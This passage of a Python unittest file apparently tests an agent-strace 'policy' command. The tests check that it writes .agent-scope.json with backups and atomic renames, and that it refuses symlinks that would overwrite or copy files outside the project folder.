        self.assertEqual(first.stderr, "")  # a new file replaces nothing
        self.assertEqual(self.scope.read_text(encoding="utf-8"), self.GENERATED)
        os.utime(self.scope, ns=(1_000_000_000, 1_000_000_000))
        before = os.stat(self.scope)

        second = self.run_cli("policy")
        self.assertEqual(second.returncode, 0, second.stdout + second.stderr)
        self.assertEqual(second.stdout, "Policy written to .agent-scope.json\n")
        self.assertEqual(second.stderr, "")
        after = os.stat(self.scope)
        self.assertEqual((after.st_ino, after.st_mtime_ns), (before.st_ino, 1_000_000_000))
        self.assertEqual(self.names(), [".agent-scope.json", "traces"])

    def test_a_second_run_replaces_the_bak(self):
        self.scope.write_text(self.HAND_WRITTEN, encoding="utf-8")
        self.assertEqual(self.run_cli("policy").returncode, 0)
        self.assertEqual(self.backup.read_text(encoding="utf-8"), self.HAND_WRITTEN)

        edited = self.HAND_WRITTEN.replace("secrets/**", "build/**")
        self.scope.write_text(edited, encoding="utf-8")
        result = self.run_cli("policy")
        self.assertEqual(result.returncode, 0, result.stdout + result.stderr)
        self.assertEqual(result.stderr, self.BACKUP_LINE.format(".agent-scope.json.agent-strace.bak"))
        self.assertEqual(self.backup.read_text(encoding="utf-8"), edited)
        self.assertEqual(self.scope.read_text(encoding="utf-8"), self.GENERATED)
        self.assertEqual(self.names(), [".agent-scope.json", ".agent-scope.json.agent-strace.bak", "traces"])

    @unittest.skipIf(os.name != "posix", "POSIX file modes")
    def test_modes(self):
        self.assertEqual(self.run_cli("policy").returncode, 0)
        self.assertEqual(stat.S_IMODE(os.stat(self.scope).st_mode), 0o644)
        self.scope.write_text(self.HAND_WRITTEN, encoding="utf-8")
        self.scope.chmod(0o640)
        self.assertEqual(self.run_cli("policy").returncode, 0)
        self.assertEqual(stat.S_IMODE(os.stat(self.scope).st_mode), 0o640)
        self.assertEqual(stat.S_IMODE(os.stat(self.backup).st_mode), 0o640)

    @unittest.skipIf(os.name != "posix" or os.geteuid() == 0, "POSIX file modes, not as root")
    def test_a_read_only_file_is_refused_as_before(self):
        for content in (self.HAND_WRITTEN, self.GENERATED):
            with self.subTest(same=content == self.GENERATED):
                self.scope.write_text(content, encoding="utf-8")
                self.scope.chmod(0o444)
                result = self.run_cli("policy")
                self.scope.chmod(0o644)
                self.assertEqual(result.returncode, 1, result.stdout + result.stderr)
                self.assertEqual(result.stdout, "")
                self.assertTrue(
                    result.stderr.endswith(
                        "PermissionError: [Errno 13] Permission denied: '.agent-scope.json'\n"
                    ),
                    result.stderr,
                )
                self.assertEqual(self.scope.read_text(encoding="utf-8"), content)
                self.assertEqual(self.names(), [".agent-scope.json", "traces"])

    def test_both_files_are_replaced_by_a_rename(self):
        from agent_trace import policy as policy_module

        self.scope.write_text(self.HAND_WRITTEN, encoding="utf-8")
        renames = []
        real_replace = os.replace

        def replace(source, target):
            renames.append((Path(source), Path(target)))
            return real_replace(source, target)

        args = argparse.Namespace(
            trace_dir=str(self.traces), session_ids=[], output=str(self.scope), dry_run=False,
        )
        out, err = io.StringIO(), io.StringIO()
        with patch("agent_trace.fileutil.os.replace", side_effect=replace), \
                redirect_stdout(out), redirect_stderr(err):
            self.assertEqual(policy_module.cmd_policy(args), 0)
        self.assertEqual([target for _, target in renames], [self.backup, Path(os.path.realpath(self.scope))])
        for source, target in renames:
            self.assertEqual(source.parent, target.parent)
            self.assertTrue(source.name.startswith(f".{target.name}."), source)
        self.assertEqual(err.getvalue(), self.BACKUP_LINE.format(self.backup))
        self.assertEqual(self.names(), [".agent-scope.json", ".agent-scope.json.agent-strace.bak", "traces"])

    def test_a_new_file_is_written_by_a_rename(self):
        from agent_trace import policy as policy_module

        renames = []
        real_replace = os.replace

        def replace(source, target):
            renames.append((Path(source), Path(target)))
            return real_replace(source, target)

        with patch("agent_trace.fileutil.os.replace", side_effect=replace):
            self.assertIsNone(policy_module.write_policy_file(self.scope, self.GENERATED))
        self.assertEqual([target for _, target in renames], [Path(os.path.realpath(self.scope))])
        self.assertEqual(renames[0][0].parent, renames[0][1].parent)
        self.assertEqual(self.scope.read_text(encoding="utf-8"), self.GENERATED)
        self.assertEqual(self.names(), [".agent-scope.json", "traces"])

    @unittest.skipIf(not hasattr(os, "symlink"), "symlinks unavailable")
    def test_a_symlinked_policy_file_stays_a_link(self):
        shared = self.root / "shared" / "scope.json"
        shared.parent.mkdir()
        shared.write_text(self.HAND_WRITTEN, encoding="utf-8")
        try:
            self.scope.symlink_to(shared)
        except OSError:
            self.skipTest("cannot create symlinks")
        result = self.run_cli("policy")
        self.assertEqual(result.returncode, 0, result.stdout + result.stderr)
        self.assertTrue(self.scope.is_symlink())
        self.assertEqual(shared.read_text(encoding="utf-8"), self.GENERATED)
        self.assertEqual(self.backup.read_text(encoding="utf-8"), self.HAND_WRITTEN)
        self.assertEqual(sorted(p.name for p in shared.parent.iterdir()), ["scope.json"])

    def test_dry_run_writes_nothing(self):
        self.scope.write_text(self.HAND_WRITTEN, encoding="utf-8")
        for argv in (("policy", "--dry-run"), ("policy", "generate", "-o", "other.json", "--dry-run")):
            with self.subTest(argv=argv):
                result = self.run_cli(*argv)
                self.assertEqual(result.returncode, 0, result.stdout + result.stderr)
                self.assertIn("Generated policy (dry run):", result.stdout)
                self.assertEqual(result.stderr, "")
                self.assertEqual(self.scope.read_text(encoding="utf-8"), self.HAND_WRITTEN)
        self.assertEqual(self.names(), [".agent-scope.json", "traces"])

    def test_output_defaults_to_agent_scope_json(self):
        from agent_trace.cli import build_parser

        self.assertEqual(build_parser().parse_args(["policy", "generate"]).output, ".agent-scope.json")


def _real(path):
    return os.path.realpath(path)


@unittest.skipIf(not hasattr(os, "symlink"), "symlinks unavailable")
class TestPolicyOutputLinks(unittest.TestCase):
    """``policy generate`` writes through a link only into the project.

    A repository can ship ``.agent-scope.json`` as a link to a file outside
    it. ``agent-strace policy`` then replaced that file and copied its
    content into ``.agent-scope.json.agent-strace.bak`` in the repository.
    Every file here is in one temporary folder.
    """

    SESSION = TestPolicyOutputBackup.SESSION
    GENERATED = TestPolicyOutputBackup.GENERATED
    THEIRS = "Host example\n"

    def setUp(self):
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.addCleanup(os.umask, os.umask(0o022))
        base = Path(tmp.name)
        self.traces = base / "traces"
        store = TraceStore(str(self.traces), redact=False)
        store.create_session(SessionMeta(session_id=self.SESSION, agent_name="claude-code", started_at=0.0))
        store.append_event(self.SESSION, TraceEvent(
            event_type=EventType.TOOL_CALL, timestamp=1.0, session_id=self.SESSION,
            data={"tool_name": "Bash", "tool_use_id": "t0", "arguments": {"command": "pytest -q"}},
        ))
        self.home = base / "home"
        self.project = base / "project"
        self.outside = base / "outside"
        for folder in (self.home, self.project, self.outside):
            folder.mkdir()
        self.theirs = self.outside / "config"
        self.theirs.write_text(self.THEIRS, encoding="utf-8")
        self.scope = self.project / ".agent-scope.json"
        self.env = without_telemetry({
            key: value for key, value in os.environ.items()
            if not key.startswith("AGENT_STRACE_") and key != "AGENT_TRACE_DIR"
        })
        self.env["HOME"] = str(self.home)
        self.env["PYTHONPATH"] = os.pathsep.join(
            item for item in (str(_SRC), self.env.get("PYTHONPATH", "")) if item
        )

    def link(self, path, target):
        try:
            path.symlink_to(target)
        except OSError:
            self.skipTest("cannot create symlinks")

    def run_cli(self, *argv, cwd=None):
        return subprocess.run(
            [sys.executable, "-m", "agent_trace.entry", "--trace-dir", str(self.traces), *argv],
            capture_output=True, text=True, encoding="utf-8", env=self.env,
            cwd=cwd or self.project, timeout=120,
        )

    def tree(self, *folders):
        """Return every name below *folders*, with each file's content and each link's target."""
        found = {}
        for folder in folders:
            for path in sorted(folder.rglob("*")):
                if path.is_symlink():
                    found[path] = ("link", os.readlink(path))
                elif path.is_file():
                    found[path] = ("file", path.read_bytes())
        return found

    def assert_refused(self, argv, given, target, folder, cwd=None):
        before = self.tree(self.project, self.outside, self.home)
        result = self.run_cli(*argv, cwd=cwd)
        self.assertEqual(result.returncode, 1, result.stdout + result.stderr)
        self.assertEqual(result.stdout, "")
        self.assertEqual(
            result.stderr, f"Not written: {given} links to {_real(target)}, outside {_real(folder)}\n",
        )
        self.assertEqual(self.tree(self.project, self.outside, self.home), before)

    def test_a_link_to_a_file_outside_is_refused(self):
        self.link(self.scope, self.theirs)
        for argv in (("policy",), ("policy", "generate"), ("policy", self.SESSION),
                     ("policy", "--output", ".agent-scope.json")):
            with self.subTest(argv=argv):
                self.assert_refused(argv, ".agent-scope.json", self.theirs, self.project)
        self.assertEqual(self.theirs.read_text(encoding="utf-8"), self.THEIRS)
        self.assertFalse((self.project / ".agent-scope.json.agent-strace.bak").exists())

    def test_a_relative_link_that_climbs_out_is_refused(self):
        self.link(self.scope, Path("..") / "outside" / "config")
        self.assert_refused(("policy",), ".agent-scope.json", self.theirs, self.project)
        # Out of the current directory but still in its folder: outside git,
        # the current directory is the project.
        sub = self.project / "sub"
        sub.mkdir()
        self.scope.unlink()
        self.scope.write_text(self.THEIRS, encoding="utf-8")
        self.link(sub / ".agent-scope.json", Path("..") / ".agent-scope.json")
        self.assert_refused(("policy",), ".agent-scope.json", self.scope, sub, cwd=sub)

    def test_a_link_inside_the_work_tree_still_works(self):
        # In a git work tree, a link may lead anywhere in it, also above the
        # current directory. It stays a link, and the backup goes beside it.
        (self.project / ".git").mkdir()
        shared = self.project / "policies" / "scope.json"
        shared.parent.mkdir()
        shared.write_text(self.THEIRS, encoding="utf-8")
        sub = self.project / "sub"
        sub.mkdir()
        self.link(sub / ".agent-scope.json", Path("..") / "policies" / "scope.json")
        result = self.run_cli("policy", cwd=sub)
        self.assertEqual(result.returncode, 0, result.stdout + result.stderr)
        self.assertEqual(result.stdout, "Policy written to .agent-scope.json\n")
        self.assertEqual(result.stderr, "Backed up the previous policy file: .agent-scope.json.agent-strace.bak\n")
        self.assertTrue((sub / ".agent-scope.json").is_symlink())
        self.assertEqual(shared.read_text(encoding="utf-8"), self.GENERATED)
        self.assertEqual((sub / ".agent-scope.json.agent-strace.bak").read_text(encoding="utf-8"), self.THEIRS)
        self.assertEqual(sorted(p.name for p in shared.parent.iterdir()), ["scope.json"])

    def test_a_link_out_of_the_work_tree_is_refused(self):
        (self.project / ".git").mkdir()
        sub = self.project / "sub"
        sub.mkdir()
        self.link(sub / ".agent-scope.json", self.theirs)
        self.assert_refused(("policy",), ".agent-scope.json", self.theirs, self.project, cwd=sub)

    def test_a_link_to_a_missing_target(self):
        # Outside: refused, and no file is made there.
        missing = self.outside / "new.json"
        self.link(self.scope, missing)
        self.assert_refused(("policy",), ".agent-scope.json", missing, self.project)
        self.assertFalse(missing.exists())
        # Inside: the file is made, and the link stays.
        self.scope.unlink()
        self.link(self.scope, "new.json")
        result = self.run_cli("policy")
        self.assertEqual(result.returncode, 0, result.stdout + result.stderr)
        self.assertEqual(result.stderr, "")
        self.assertTrue(self.scope.is_symlink())
        self.assertEqual((self.project / "new.json").read_text(encoding="utf-8"), self.GENERATED)

    def test_a_chain_of_links(self):
        # Each hop is followed: the file at the end decides.
        hop = self.project / "hop.json"
        self.link(hop, self.theirs)
        self.link(self.scope, "hop.json")
        self.assert_refused(("policy",), ".agent-scope.json", self.theirs, self.project)

        shared = self.project / "shared.json"
        shared.write_text(self.THEIRS, encoding="utf-8")
        hop.unlink()
        self.link(hop, "shared.json")
        result = self.run_cli("policy")
        self.assertEqual(result.returncode, 0, result.stdout + result.stderr)
        self.assertEqual(shared.read_text(encoding="utf-8"), self.GENERATED)
        self.assertTrue(self.scope.is_symlink() and hop.is_symlink())

    def test_a_loop_of_links_is_refused(self):
        self.link(self.scope, "loop.json")
        self.link(self.project / "loop.json", ".agent-scope.json")
        before = self.tree(self.project)
        result = self.run_cli("policy")
        self.assertEqual((result.returncode, result.stdout), (1, ""))
        self.assertEqual(result.stderr, "Not written: .agent-scope.json is a link that does not resolve to a file\n")
        self.assertEqual(self.tree(self.project), before)

    def test_output_through_a_linked_folder_is_refused(self):
        self.link(self.project / "policies", self.outside)
        self.assert_refused(
            ("policy", "-o", os.path.join("policies", "config")), os.path.join("policies", "config"),
            self.theirs, self.project,
        )

    def test_backup_folder_out_of_the_project_is_refused(self):
        # A linked folder out of the project, holding a link back in: the
        # target is inside, but the backup beside the link would be written
        # in the folder outside.
        shared = self.project / "shared.json"
        shared.write_text(self.THEIRS, encoding="utf-8")
        self.link(self.project / "policies", self.outside)
        self.link(self.outside / "scope.json", shared)
        before = self.tree(self.project, self.outside)
        given = os.path.join("policies", "scope.json")
        result = self.run_cli("policy", "-o", given)
        self.assertEqual((result.returncode, result.stdout), (1, ""), result.stderr)
        self.assertEqual(
            result.stderr,
            f"Not written: the folder of {given} links to {_real(self.outside)}, outside {_real(self.project)}\n",
        )
        self.assertEqual(self.tree(self.project, self.outside), before)

    def test_output_naming_a_file_outside_itself_is_written(self):
        # --output is not a link here: the file it names is the one written.
        result = self.run_cli("policy", "-o", str(self.theirs))
        self.assertEqual(result.returncode, 0, result.stdout + result.stderr)
        self.assertEqual(self.theirs.read_text(encoding="utf-8"), self.GENERATED)
        self.assertEqual(
            (self.outside / "config.agent-strace.bak").read_text(encoding="utf-8"), self.THEIRS,
        )

    def test_a_work_tree_that_holds_the_home_folder_does_not_count(self):
        # A dotfiles repository in the home folder: the project is then the
        # current directory, so a link to another file in the home folder
        # is refused.
        (self.home / ".git").mkdir()
        project = self.home / "download"
        project.mkdir()
        notes = self.home / "notes.txt"
        notes.write_text(self.THEIRS, encoding="utf-8")
        self.link(project / ".agent-scope.json", Path("..") / "notes.txt")
        self.assert_refused(("policy",), ".agent-scope.json", notes, project, cwd=project)


if __name__ == "__main__":
    unittest.main()
